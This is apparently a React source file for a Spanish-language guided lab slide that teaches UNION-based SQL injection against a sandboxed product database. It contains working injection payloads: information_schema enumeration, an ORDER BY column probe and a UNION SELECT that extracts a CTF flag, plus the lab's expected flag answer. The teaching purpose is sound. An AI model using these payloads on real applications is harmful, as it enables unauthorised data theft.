import { SlideShell } from '@/components/SlideUI';
import { GuidedLab, type LabStep } from '@/components/GuidedLab';
import type { QueryResult, SchemaInfo } from '@/hooks/useSqlEngine';

interface LabSlideProps {
  number: number;
  total: number;
  executeFn: (sql: string) => Promise<QueryResult>;
  schema: SchemaInfo;
  ready: boolean;
}

export function SlideLabUnionBased({ number, total, executeFn, schema, ready }: LabSlideProps) {
  const steps: LabStep[] = [
    {
      id: 1,
      title: 'Mapear el esquema con information_schema',
      objective: 'Descubrir qué tablas existen en la base de datos usando information_schema.tables.',
      explanation: (
        <>
          <p>En un ataque real, <strong className="text-slate-200">no conoces el esquema</strong>. El primer paso es enumerar las tablas. PostgreSQL expone el catálogo mediante vistas ANSI estándar.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT table_name FROM information_schema.tables
WHERE table_schema = 'public';`}</pre>
          <p className="mt-2"><strong className="text-slate-200">¿Por qué information_schema?</strong> Es un estándar ANSI — funciona en PostgreSQL, MySQL, SQL Server y Oracle. El atacante no necesita adivinar el DBMS para enumerar tablas.</p>
        </>
      ),
      hint: 'Consulta information_schema.tables filtrando por table_schema = public',
      hintLevel2: "SELECT table_name FROM information_schema.tables WHERE table_schema = 'public';",
      expectedQueryContains: ['information_schema', 'tables'],
      successMessage: 'Ahora conoces todas las tablas: users, products, orders, sessions, flag_secrets. La tabla flag_secrets es el objetivo.',
      initialQuery: `SELECT table_name FROM information_schema.tables WHERE table_schema = 'public';`,
    },
    {
      id: 2,
      title: 'Enumerar columnas de flag_secrets',
      objective: 'Descubrir qué columnas tiene la tabla flag_secrets.',
      explanation: (
        <>
          <p>Sabiendo que existe <code className="text-slate-300">flag_secrets</code>, ahora enumeramos sus columnas con <code className="text-slate-300">information_schema.columns</code>.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT column_name, data_type
FROM information_schema.columns
WHERE table_name = 'flag_secrets';`}</pre>
          <p className="mt-2">Esta vista nos da el nombre y tipo de cada columna. Necesitamos saber qué columnas tienen los datos que queremos exfiltrar.</p>
        </>
      ),
      hint: 'Consulta information_schema.columns filtrando por table_name = flag_secrets',
      hintLevel2: "SELECT column_name, data_type FROM information_schema.columns WHERE table_name = 'flag_secrets';",
      expectedQueryContains: ['information_schema', 'columns', 'flag_secrets'],
      successMessage: 'La tabla flag_secrets tiene: id, flag_key, flag_value. Sabemos exactamente qué columnas leer.',
      initialQuery: `SELECT column_name, data_type FROM information_schema.columns WHERE table_name = 'flag_secrets';`,
    },
    {
      id: 3,
      title: 'Confirmar número de columnas de la query original',
      objective: 'Verificar que la query original devuelve 2 columnas usando ORDER BY incremental.',
      explanation: (
        <>
          <p>Antes de usar UNION, necesitamos confirmar <strong className="text-slate-200">cuántas columnas</strong> devuelve la consulta original. La técnica: <code className="text-slate-300">ORDER BY N</code> — si N excede el número de columnas, hay error.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`-- Si hay 2 columnas:
ORDER BY 1  → ✓ (funciona)
ORDER BY 2  → ✓ (funciona)
ORDER BY 3  → ✗ (ERROR)`}</pre>
          <p className="mt-2">La app original hace <code className="text-slate-300">SELECT name, price FROM products WHERE category = 'INPUT'</code>. Inyectamos <code className="text-slate-300">' ORDER BY 3 --</code> para probar.</p>
        </>
      ),
      hint: "Inyecta: ' ORDER BY 3 -- para ver si da error (significa que hay menos de 3 columnas)",
      hintLevel2: "SELECT name, price FROM products WHERE category = 'Peripherals' ORDER BY 3 --';",
      expectedQueryContains: ['order by 3'],
      successMessage: '¡Error! ORDER BY 3 falla, lo que confirma que la query original tiene solo 2 columnas. Ahora podemos usar UNION SELECT con 2 columnas.',
      initialQuery: `SELECT name, price FROM products WHERE category = 'Peripherals' ORDER BY 3 --';\n-- Si da error, hay menos de 3 columnas`,
    },
    {
      id: 4,
      title: 'Exfiltrar el flag con UNION SELECT',
      objective: 'Construir el payload UNION completo para extraer sqli_flag_1 de flag_secrets.',
      explanation: (
        <>
          <p>Ahora unimos todo: cerramos el string, usamos UNION SELECT con 2 columnas (flag_key, flag_value), filtramos por el flag que queremos, y comentamos el resto.</p>
          <pre className="font-mono text-xs text-amber-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT name, price FROM products
WHERE category = ''
  UNION
  SELECT flag_key, flag_value FROM flag_secrets
  WHERE flag_key = 'sqli_flag_1'
-- ' AND stock > 0`}</pre>
          <p className="mt-2">El <code className="text-slate-300">--</code> al final es crítico: neutraliza cualquier cláusula adicional que la app podría añadir después del input. Sin el comentario, la sintaxis se rompería.</p>
        </>
      ),
      hint: "Payload: ' UNION SELECT flag_key, flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_1' --",
      hintLevel2: "SELECT name, price FROM products WHERE category = '' UNION SELECT flag_key, flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_1' --';",
      expectedFlag: 'SQLI{un10n_b4s3d_4tt4ck_m4st3r}',
      successMessage: '¡Flag capturada! Has mapeado el esquema, confirmado columnas, y exfiltrado datos secretos usando UNION. Este es el ataque SQLi más común y efectivo.',
      initialQuery: `SELECT name, price FROM products WHERE category = ''\nUNION SELECT flag_key, flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_1' --';\n-- El flag aparecerá como un producto más`,
    },
  ];

  return (
    <SlideShell
      section="Laboratorio"
      title="Lab 2: UNION-Based SQLi — Guiado"
      subtitle="Mapear esquema, confirmar columnas y exfiltrar con UNION"
      number={number}
      total={total}
      accent="red"
    >
      <GuidedLab
        title="Laboratorio: UNION-Based SQL Injection"
        flagTarget="sqli_flag_1"
        steps={steps}
        executeFn={executeFn}
        schema={schema}
        ready={ready}
        accent="red"
      />
    </SlideShell>
  );
}
